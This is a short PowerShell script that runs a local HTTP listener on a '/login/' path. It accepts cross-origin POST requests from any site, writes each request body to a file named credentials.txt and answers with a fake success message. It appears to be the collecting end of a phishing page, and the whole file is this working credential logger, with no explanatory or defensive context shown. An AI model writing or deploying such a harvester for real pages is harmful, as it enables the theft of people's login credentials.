$listener = New-Object System.Net.HttpListener
$listener.Prefixes.Add("http://localhost:3000/login/")
$listener.Start()

Write-Host "Listening on http://localhost:3000/login/"
Write-Host "Logs will be saved to $(Get-Location)\credentials.txt"

while ($listener.IsListening) {
    $context = $listener.GetContext()
    $request = $context.Request
    $response = $context.Response

    # CORS headers
    $response.AddHeader("Access-Control-Allow-Origin", "*")
    $response.AddHeader("Access-Control-Allow-Methods", "POST, OPTIONS")
    $response.AddHeader("Access-Control-Allow-Headers", "Content-Type")

    if ($request.HttpMethod -eq "OPTIONS") {
        $response.StatusCode = 200
        $response.Close()
        continue
    }

    if ($request.HttpMethod -eq "POST") {
        $reader = New-Object System.IO.StreamReader($request.InputStream)
        $body = $reader.ReadToEnd()
        
        $logEntry = "[$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')] $body"
        Add-Content -Path "credentials.txt" -Value $logEntry
        
        Write-Host "Logged: $body"

        $buffer = [System.Text.Encoding]::UTF8.GetBytes('{"success":true}')
        $response.ContentLength64 = $buffer.Length
        $response.OutputStream.Write($buffer, 0, $buffer.Length)
    } else {
        $response.StatusCode = 404
    }
    
    $response.Close()
}
